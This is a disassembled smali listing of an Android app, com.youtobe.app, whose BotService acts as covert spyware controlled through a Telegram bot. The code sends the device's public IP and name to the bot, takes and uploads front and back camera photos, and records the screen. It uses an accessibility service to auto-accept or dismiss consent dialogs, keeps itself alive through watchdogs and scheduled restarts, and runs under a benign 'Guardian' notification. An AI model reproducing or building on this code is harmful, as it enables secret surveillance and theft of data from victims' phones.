    invoke-virtual {p5}, Ljava/lang/String;->isEmpty()Z

    move-result p1

    if-eqz p1, :cond_47

    .line 738
    :cond_45
    const-string p5, "connection hariye gechilo"

    :cond_47
    invoke-virtual {v2, p5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83c\udf10 Network: "

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 739
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->networkTypeName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83d\udd0b Battery: "

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 740
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->batteryPct()I

    move-result p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, "%"

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 741
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->batteryExempt()Z

    move-result p0

    if-eqz p0, :cond_70

    const-string p0, ""

    goto :goto_72

    :cond_70
    const-string p0, "\n\u26a0\ufe0f Battery optimization ON \u2014 app khule Allow din"

    :goto_72
    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 733
    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_7c
    .catchall {:try_start_2 .. :try_end_7c} :catchall_7c

    :catchall_7c
    return-void
.end method

.method synthetic lambda$scheduleFrameFallback$28$com-youtobe-app-BotService(I)V
    .registers 7

    .line 0
    const-string v0, "frame_"

    const-string v1, "frame fallback chalu "

    const-wide/16 v2, 0x2710

    .line 3915
    :try_start_6
    invoke-static {v2, v3}, Ljava/lang/Thread;->sleep(J)V
    :try_end_9
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_9} :catch_9

    .line 3919
    :catch_9
    :try_start_9
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->hasLiveSession()Z

    move-result v2

    if-nez v2, :cond_65

    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->isBusy()Z

    move-result v2

    if-nez v2, :cond_65

    .line 3920
    invoke-static {}, Lcom/youtobe/app/FrameVideo;->isRunning()Z

    move-result v2

    if-eqz v2, :cond_1c

    goto :goto_65

    .line 3924
    :cond_1c
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->cancelConsentAutoclick()V

    .line 3925
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isConsentDialogVisible()Z

    move-result v2

    if-eqz v2, :cond_28

    .line 3926
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->dismissTopDialog()V

    .line 3928
    :cond_28
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "s"

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3929
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u26a0\ufe0f Consent auto-accept holo na \u2014\naccessibility frame mode e record korchi (kono tap lagbe na)\n\u2139\ufe0f fps kom hobe, kintu video ashbe"

    invoke-virtual {v1, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3932
    new-instance v1, Ljava/io/File;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getCacheDir()Ljava/io/File;

    move-result-object p0

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 3933
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v3

    invoke-virtual {v2, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v0, ".mp4"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, p0, v0}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3932
    invoke-static {v1, p1}, Lcom/youtobe/app/FrameVideo;->record(Ljava/io/File;I)V

    goto :goto_7b

    .line 3921
    :cond_65
    :goto_65
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->cancelConsentAutoclick()V
    :try_end_68
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_68} :catch_69

    goto :goto_7b

    :catch_69
    move-exception p0

    .line 3935
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "frame fallback fail: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :goto_7b
    return-void
.end method

.method synthetic lambda$sendIp$20$com-youtobe-app-BotService()V
    .registers 6

    .line 0
    const-string v0, "\ud83c\udf10 Public IP: "

    .line 2534
    :try_start_2
    new-instance v1, Ljava/net/URL;

    const-string v2, "https://api.ipify.org"

    invoke-direct {v1, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 2535
    invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v1

    check-cast v1, Ljava/net/HttpURLConnection;

    const/16 v2, 0x2710

    .line 2536
    invoke-virtual {v1, v2}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 2537
    new-instance v2, Ljava/io/BufferedReader;

    new-instance v3, Ljava/io/InputStreamReader;

    .line 2538
    invoke-virtual {v1}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v1

    const-string v4, "UTF-8"

    invoke-direct {v3, v1, v4}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/lang/String;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 2539
    invoke-virtual {v2}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v1

    .line 2540
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V

    .line 2541
    iget-object v2, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udcf1 "

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_48
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_48} :catch_49

    return-void

    :catch_49
    move-exception v0

    .line 2543
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c IP: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$startPolling$3$com-youtobe-app-BotService(I)V
    .registers 2

    .line 300
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->pollLoop(I)V

    return-void
.end method

.method synthetic lambda$takeCam$26$com-youtobe-app-BotService(Z[BLjava/lang/String;)V
    .registers 5

    .line 0
    if-eqz p3, :cond_16

    .line 3761
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "\u274c Pic neya jay nai: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_16
    if-eqz p1, :cond_1b

    .line 3763
    const-string p1, "\ud83e\udd33 Front camera"

    goto :goto_1d

    :cond_1b
    const-string p1, "\ud83d\udcf7 Back camera"

    .line 3764
    :goto_1d
    iget-object p3, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "cam.jpg"

    invoke-virtual {p3, p1, p2, v0}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_2e

    .line 3765
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\u274c Photo pathano jay nai"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :cond_2e
    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .registers 2

    const/4 p0, 0x0

    return-object p0
.end method

.method public onDestroy()V
    .registers 4

    const/4 v0, 0x0

    .line 4838
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->started:Z

    .line 4839
    sput-boolean v0, Lcom/youtobe/app/BotService;->running:Z

    .line 4841
    :try_start_5
    invoke-static {}, Lcom/youtobe/app/LiveView;->stop()V
    :try_end_8
    .catchall {:try_start_5 .. :try_end_8} :catchall_8

    .line 4844
    :catchall_8
    iget v0, p0, Lcom/youtobe/app/BotService;->pollGen:I

    add-int/lit8 v0, v0, 0x1

    iput v0, p0, Lcom/youtobe/app/BotService;->pollGen:I

    .line 4845
    iget-object v0, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    if-eqz v0, :cond_17

    iget-object v0, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V

    .line 4846
    :cond_17
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_1e

    invoke-virtual {v0}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 4847
    :cond_1e
    iget-object v0, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    const/4 v1, 0x0

    if-eqz v0, :cond_28

    .line 4848
    invoke-virtual {v0, v1}, Landroid/os/Handler;->removeCallbacksAndMessages(Ljava/lang/Object;)V

    .line 4849
    iput-object v1, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    .line 4852
    :cond_28
    :try_start_28
    iget-object v0, p0, Lcom/youtobe/app/BotService;->netCb:Landroid/net/ConnectivityManager$NetworkCallback;

    if-eqz v0, :cond_3b

    .line 4853
    const-string v0, "connectivity"

    .line 4854
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    if-eqz v0, :cond_3b

    .line 4855
    iget-object v2, p0, Lcom/youtobe/app/BotService;->netCb:Landroid/net/ConnectivityManager$NetworkCallback;

    invoke-virtual {v0, v2}, Landroid/net/ConnectivityManager;->unregisterNetworkCallback(Landroid/net/ConnectivityManager$NetworkCallback;)V
    :try_end_3b
    .catchall {:try_start_28 .. :try_end_3b} :catchall_3b

    .line 4859
    :catchall_3b
    :cond_3b
    iput-object v1, p0, Lcom/youtobe/app/BotService;->netCb:Landroid/net/ConnectivityManager$NetworkCallback;

    const-wide/16 v0, 0x2710

    .line 4861
    invoke-direct {p0, v0, v1}, Lcom/youtobe/app/BotService;->scheduleServiceRestart(J)V

    .line 4863
    invoke-static {p0}, Lcom/youtobe/app/BotWatchdogJobService;->scheduleOneShot(Landroid/content/Context;)V

    .line 4864
    iget-object v0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    if-eqz v0, :cond_54

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->isHeld()Z

    move-result v0

    if-eqz v0, :cond_54

    iget-object v0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->release()V

    .line 4865
    :cond_54
    invoke-super {p0}, Landroid/app/Service;->onDestroy()V

    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .registers 10

    .line 159
    const-string p2, "\u23f3 Starting\u2026"

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getApplicationContext()Landroid/content/Context;

    move-result-object p3

    invoke-static {p3}, Lcom/youtobe/app/Config;->init(Landroid/content/Context;)V

    .line 162
    :try_start_9
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getApplicationContext()Landroid/content/Context;

    move-result-object p3

    invoke-static {p3}, Lcom/youtobe/app/Relay;->init(Landroid/content/Context;)V

    .line 163
    new-instance p3, Lcom/youtobe/app/BotService$25;

    invoke-direct {p3, p0}, Lcom/youtobe/app/BotService$25;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-static {p3}, Lcom/youtobe/app/Relay;->setListener(Lcom/youtobe/app/Relay$Listener;)V
    :try_end_18
    .catchall {:try_start_9 .. :try_end_18} :catchall_19

    goto :goto_2b

    :catchall_19
    move-exception p3

    .line 165
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "Relay init fail: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p3

    invoke-static {p3}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :goto_2b
    if-nez p1, :cond_2f

    const/4 p1, 0x0

    goto :goto_33

    .line 167
    :cond_2f
    invoke-virtual {p1}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p1

    .line 169
    :goto_33
    iget-boolean p3, p0, Lcom/youtobe/app/BotService;->started:Z

    const/4 v0, 0x1

    if-eqz p3, :cond_62

    const-string p3, "com.youtobe.app.RELOAD_CONFIG"

    invoke-virtual {p3, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_62

    .line 171
    :try_start_40
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz p1, :cond_47

    invoke-virtual {p1}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 172
    :cond_47
    invoke-static {}, Lcom/youtobe/app/Config;->load()V

    .line 173
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    .line 174
    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->startPolling(Z)V

    .line 175
    sget-object p1, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p2, Lcom/youtobe/app/BotService$26;

    invoke-direct {p2, p0}, Lcom/youtobe/app/BotService$26;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {p1, p2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_5e
    .catchall {:try_start_40 .. :try_end_5e} :catchall_5e

    .line 187
    :catchall_5e
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->scheduleHeartbeat()V

    return v0

    .line 190
    :cond_62
    sput-boolean v0, Lcom/youtobe/app/BotService;->running:Z

    .line 191
    iget-boolean p1, p0, Lcom/youtobe/app/BotService;->started:Z

    if-nez p1, :cond_159

    .line 192
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->started:Z

    .line 193
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    .line 194
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->createChannel()V

    const/high16 p1, 0x40000000    # 2.0f

    const/16 p3, 0x22

    const/16 v1, 0x1d

    const/16 v2, 0xa

    .line 196
    :try_start_7c
    const-string v3, "\ud83d\udee1\ufe0f Guardian"

    invoke-direct {p0, v3, p2}, Lcom/youtobe/app/BotService;->buildNotif(Ljava/lang/String;Ljava/lang/String;)Landroid/app/Notification;

    move-result-object v3

    .line 197
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v4, v1, :cond_a5

    .line 201
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I
    :try_end_88
    .catchall {:try_start_7c .. :try_end_88} :catchall_a9

    if-lt v4, p3, :cond_8c

    move v4, p1

    goto :goto_8d

    :cond_8c
    move v4, v0

    .line 205
    :goto_8d
    :try_start_8d
    const-string v5, "android.permission.CAMERA"

    invoke-virtual {p0, v5}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v5

    if-nez v5, :cond_97

    or-int/lit8 v4, v4, 0x40

    .line 209
    :cond_97
    const-string v5, "android.permission.RECORD_AUDIO"

    invoke-virtual {p0, v5}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v5
    :try_end_9d
    .catchall {:try_start_8d .. :try_end_9d} :catchall_a1

    if-nez v5, :cond_a1

    or-int/lit16 v4, v4, 0x80

    .line 215
    :catchall_a1
    :cond_a1
    :try_start_a1
    invoke-virtual {p0, v2, v3, v4}, Lcom/youtobe/app/BotService;->startForeground(ILandroid/app/Notification;I)V

    goto :goto_10a

    .line 217
    :cond_a5
    invoke-virtual {p0, v2, v3}, Lcom/youtobe/app/BotService;->startForeground(ILandroid/app/Notification;)V
    :try_end_a8
    .catchall {:try_start_a1 .. :try_end_a8} :catchall_a9

    goto :goto_10a

    :catchall_a9
    move-exception v3

    .line 221
    new-instance v4, Ljava/lang/StringBuilder;

    const-string v5, "startForeground fail: "

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 223
    :try_start_bb
    sget v3, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v4, 0x1a

    if-lt v3, v4, :cond_c9

    .line 224
    new-instance v3, Landroid/app/Notification$Builder;

    const-string v4, "guardian_silent_v2"

    invoke-direct {v3, p0, v4}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    goto :goto_ce

    .line 225
    :cond_c9
    new-instance v3, Landroid/app/Notification$Builder;

    invoke-direct {v3, p0}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;)V

    .line 226
    :goto_ce
    const-string v4, "Guardian"

    invoke-virtual {v3, v4}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v4

    const v5, 0x108007c

    .line 227
    invoke-virtual {v4, v5}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v4

    .line 228
    invoke-virtual {v4, v0}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;

    .line 229
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v4, v1, :cond_f0

    .line 230
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v1, p3, :cond_e7

    goto :goto_e8

    :cond_e7
    move p1, v0

    .line 233
    :goto_e8
    invoke-virtual {v3}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object p3

    invoke-virtual {p0, v2, p3, p1}, Lcom/youtobe/app/BotService;->startForeground(ILandroid/app/Notification;I)V

    goto :goto_10a

    .line 235
    :cond_f0
    invoke-virtual {v3}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object p1

    invoke-virtual {p0, v2, p1}, Lcom/youtobe/app/BotService;->startForeground(ILandroid/app/Notification;)V
    :try_end_f7
    .catchall {:try_start_bb .. :try_end_f7} :catchall_f8

    goto :goto_10a

    :catchall_f8
    move-exception p1

    .line 238
    new-instance p3, Ljava/lang/StringBuilder;

    const-string v1, "startForeground fallback fail: "

    invoke-direct {p3, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 241
    :goto_10a
    sput-object p2, Lcom/youtobe/app/BotService;->lastNotifText:Ljava/lang/String;

    .line 245
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->acquireWakeLock()V

    .line 248
    :try_start_10f
    new-instance p1, Landroid/os/HandlerThread;

    const-string p2, "YoutobeLoc"

    invoke-direct {p1, p2}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    iput-object p1, p0, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 249
    invoke-virtual {p1}, Landroid/os/HandlerThread;->start()V

    .line 250
    new-instance p1, Landroid/os/Handler;

    iget-object p2, p0, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    invoke-virtual {p2}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object p2

    invoke-direct {p1, p2}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object p1, p0, Lcom/youtobe/app/BotService;->locHandler:Landroid/os/Handler;
    :try_end_128
    .catch Ljava/lang/Exception; {:try_start_10f .. :try_end_128} :catch_128

    .line 254
    :catch_128
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->registerSystemReceivers()V

    .line 255
    invoke-static {p0}, Lcom/youtobe/app/MyAccessibilityService;->refreshBlocked(Landroid/content/Context;)V

    .line 257
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->registerNetworkMonitor()V

    .line 259
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->restoreGpsIfNeeded()V

    .line 260
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->startWatchdog()V

    .line 261
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->startPolling()V

    .line 263
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->isOn(Landroid/content/Context;)Z

    move-result p1

    if-eqz p1, :cond_143

    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->start(Landroid/content/Context;)V

    .line 265
    :cond_143
    invoke-static {p0}, Lcom/youtobe/app/LockOverlay;->reapplyIfLocked(Landroid/content/Context;)V

    .line 266
    sget-object p1, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p2, Lcom/youtobe/app/BotService$27;

    invoke-direct {p2, p0}, Lcom/youtobe/app/BotService$27;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {p1, p2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 267
    new-instance p2, Lcom/youtobe/app/BotService$28;

    invoke-direct {p2, p0}, Lcom/youtobe/app/BotService$28;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {p1, p2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    goto :goto_164

    .line 268
    :cond_159
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-nez p1, :cond_164

    .line 269
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    .line 272
    :cond_164
    :goto_164
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->scheduleHeartbeat()V

    .line 273
    invoke-static {p0}, Lcom/youtobe/app/BotWatchdogJobService;->schedule(Landroid/content/Context;)V

    .line 274
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->startWatchdog()V

    return v0
.end method

.method public onTaskRemoved(Landroid/content/Intent;)V
    .registers 4

    .line 4808
    const-string v0, "onTaskRemoved \u2014 restart scheduling"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 4809
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->scheduleHeartbeat()V

    const-wide/16 v0, 0x1388

    .line 4810
    invoke-direct {p0, v0, v1}, Lcom/youtobe/app/BotService;->scheduleServiceRestart(J)V

    .line 4811
    invoke-static {p0}, Lcom/youtobe/app/BotWatchdogJobService;->scheduleOneShot(Landroid/content/Context;)V

    .line 4812
    invoke-super {p0, p1}, Landroid/app/Service;->onTaskRemoved(Landroid/content/Intent;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass0 (com.youtobe.app.BotService$0)
.class public final synthetic Lcom/youtobe/app/BotService$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/media/MediaPlayer$OnCompletionListener;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final onCompletion(Landroid/media/MediaPlayer;)V
    .registers 2

    .line 0
    invoke-static {p1}, Lcom/youtobe/app/BotService;->lambda$playAudioFile$22(Landroid/media/MediaPlayer;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass1 (com.youtobe.app.BotService$1)
.class Lcom/youtobe/app/BotService$1;
.super Landroid/net/ConnectivityManager$NetworkCallback;
.source "BotService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->registerNetworkMonitor()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;

.field final synthetic val$cm:Landroid/net/ConnectivityManager;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;Landroid/net/ConnectivityManager;)V
    .registers 3

    .line 449
    iput-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$1;->val$cm:Landroid/net/ConnectivityManager;

    invoke-direct {p0}, Landroid/net/ConnectivityManager$NetworkCallback;-><init>()V

    return-void
.end method


# virtual methods
.method public onAvailable(Landroid/net/Network;)V
    .registers 2

    .line 452
    iget-object p1, p0, Lcom/youtobe/app/BotService$1;->this$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$1;->val$cm:Landroid/net/ConnectivityManager;

    invoke-static {p1, p0}, Lcom/youtobe/app/BotService;->access$000(Lcom/youtobe/app/BotService;Landroid/net/ConnectivityManager;)V

    return-void
.end method

.method public onCapabilitiesChanged(Landroid/net/Network;Landroid/net/NetworkCapabilities;)V
    .registers 3

    if-eqz p2, :cond_11

    const/16 p1, 0x10

    .line 458
